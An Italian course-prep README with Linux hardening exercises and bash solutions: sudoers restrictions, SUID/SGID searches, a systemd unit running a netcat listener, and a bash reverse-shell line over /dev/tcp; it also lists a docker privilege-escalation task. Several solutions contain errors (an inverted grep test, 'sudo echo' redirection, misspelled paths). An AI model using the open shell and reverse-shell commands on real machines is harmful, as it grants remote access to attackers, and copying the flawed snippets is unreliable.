# Hardening

Lista di alcuni esercizi di preparazione alla prova pratica nella parte di hardening, dal Moodle del corso. 

Prerequisiti per svolgere gli esercizi è creare una virtual machine con Debian 13, lo stesso ambiente in sede d'esame, dove sarà presente una macchina virtuale VirutalBox, accessibile in ssh. 
È preferibile interagire su ssh, per poter copiare ed incollare direttamente dal terminale. Per simulare lo stesso ambiente da terminale si può usare un container docker: 
```sh
    docker run -it --rm --name hardening -v .:/home/ debian:13
```

Le soluzioni dovranno essere inserite in un file bash, oltre ad eseguire comandi se si dovessero modificare file di configurazione si possono usare i comandi ```sed```, per modificare file inplace, o ```awk``` che applica delle modifiche a tutte le righe di un file che rispettano una certa espressione regolare. 
Altrimenti si può usare la sintassi Here Documents per includere configurazioni a più righe:
```sh
    cat - > {nome-file} << EOF 
        ...
        ...
    EOF
```

## Lista Esercizi

 1. Configura sudo affinchè un utente possa eseguire solo un comando specifico (e.s: nmap)
 2. Configura sudo affinchè un utente possa eseguire solo un comando specifico ma senza un parametro (e.s: si puo eseguire nmap ma non nmap -p) (Nota: si possono mettere espressioni regolari nel file sudoers)
 3. Cercare tutti gli eseguibili con SUID
 4. Cercare tutti gli eseguibili con SGID
 5. Creare uno unit file di Systemd per permettere una shell aperta a tutti sulla rete (netcat in modalità listen con il processo /bin/bash) e provare a connettersi dalla propria macchina usando netcat
 6. Installare e configurare un modulo PAM per richiedere caratteristiche minime alla password (min 8 caratteri, maiuscole, minuscole e simboli)
 7. Imposta una password a GRUB così da non permettere l'avvio del sistema operativo con parametri del kernel non standard
 8. Rendi la cartella /var/log leggibile solo da root
 9. Configura un utente per poter fare cat dei logs ma non essere amministratore (va configurato sudoers in modo opportuno)
 10. Trova tutti i processi che hanno un file descriptor aperto dentro la cartella /var/log (il comando lsof tornerà comodo)
 11. Usa docker per effettuare un privilege escalation
 12. Cercare se esiste un qualche file all'interno della home di un utente che sia scrivibile da tutti gli utenti
 13. Cercare se esiste una cartella all'interno della home di un utente che sia scrivibile da tutti gli utenti
 14. Creare un utente con la password che scade ogni giorno
 15. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22)
 16. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) dall'IP 1.2.3.4 e ad un webserver da qualunque IP (TCP port 80 e 443)
 17. Imposta Iptables affinchè sia bloccato tutto il traffico Internet sulla macchina (gli utenti non possono navigare) ma sia funzionante il webserver (TCP port 80 e 443)
 18. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) e ad un webserver (TCP port 80 e 443)

### 1

Bisogna modificare il file sudoers ```/ect/sudoers```, oppure creare un file per l'utente specifico in ```/etc/sudoers.d/```, verificando che vengano letti con l'opzione ```@includedir /etc/sudoers.d```. 
Per limitare l'uso di sudo bisogna specificare il percorso ai file possibili da eseguire per quell'utente:
```sh
    <nome-utente>   ALL=(ALL) NOPASSWD: /path/to/file 
```
L'opzione ```NOPASSWD``` è opzionale. Questo va tendenzialmente inserito alla fine del file, per appenderlo si può usare il comando ```tee```. La [prima opzione](./1-1.sh) per modificare direttamente il file sudoers: 
```sh
    echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH" | sudo tee -a /etc/sudoers
```
Dove la variabile ```$YOURUSER``` è il nome utente e ```$COMMANDPATH``` è il percorso per il comando, nell'esempio ```/usr/bin/nmap``` o ```/bin/nmap```. 
Per la [seconda opzione](./1-2.sh) si crea un altro file cartella ```sudoers.d```:
```sh
    sudo echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH" > "/etc/sudoers.d/00_$YOURUSER"
```
Controllando che sia presente nel file sudoers la flag indicata prima:
```sh
if [ ! -z $(grep "@includedir /etc/sudoers.d" "/etc/sudoers" ) ]; then 
    echo "@includedir /etc/sudoers.d" |  sudo tee -a "/etc/sudoers"
fi
```

### 2

La soluzione è equivalente alla precedente, ma bisogna aggiungere un'espressione regolare per impedire di usare le flag per il comando indicato. Per indicare un'espressione regolare si inserisce un ```^``` prima dell'espressione regolare, ed ```$``` al termine. Si vuole impedire di poter usare il carattere ```-```, ma potendo comunque passare argomenti, quindi si ha ```^[^-]*$```:
```sh
    echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH ^[^-]*$" | sudo tee -a /etc/sudoers
``` 

### 3

Si può usare il comando ```find``` per cercare tra tutti i file su una directory ```$SEARCHPATH```, se sono eseguibili con la flag ```-executable```, questo controlla se sono eseguibili solo per l'utente corrente quindi si lancia con sudo per avere i permessi di root in esecuzione. Si cercano solo i file regolari con l'opzione ```-type f```, e tra questi si cercano quelli con il bit SUID settato, in versione simbolica ```u=s```, si cerca vincola con la flag ```-perm -u=s```:
```sh
    sudo find $SEARCHPATH -executable -type f -perm -u=s
```

### 4 

Analogo al precedente, ma bisogna controllare il bit SGID, ```g=s```:
```sh
    sudo find $SEARCHPATH -executable -type f -perm -g=s
```

### 5

Per creare un unit file bisogna creare un file ```/etc/systmed/system/<nome-servizio>.service```, definendo i comandi all'avvio nel parametro ```ExecStart```, sotto ```[Service]```:
```sh
[Service]
ExecStart=/usr/bin/nc -lvp $PORT
```
Dove ```$PORT``` è la porta usata dalla connessione, questo avvia una connessione TCP in ascolto da qualunque indirizzo. Si inserisce nel file con la sintassi Here Documents:
```sh
cat - > /etc/systemd/system/ex5.service << EOF
[Service]
ExecStart=/usr/bin/nc -lvp $PORT
EOF
```
In seguito bisogna riavviare systemd, ed avviare il nuovo servizio:
```sh
systemctl daemon-reload
systemctl enable <nome-servizio>
```

Per connettersi si può effettuare il comando:
```sh
/bin/bash -i >& /dev/tcp/$HOST/$PORT 0>&1
```
Dove ```$HOST``` è l'indirizzo della macchina, se è la stessa si può usare l'indirizzo di localhost. 

<!-- TODO fix, al contrario -->

### 6


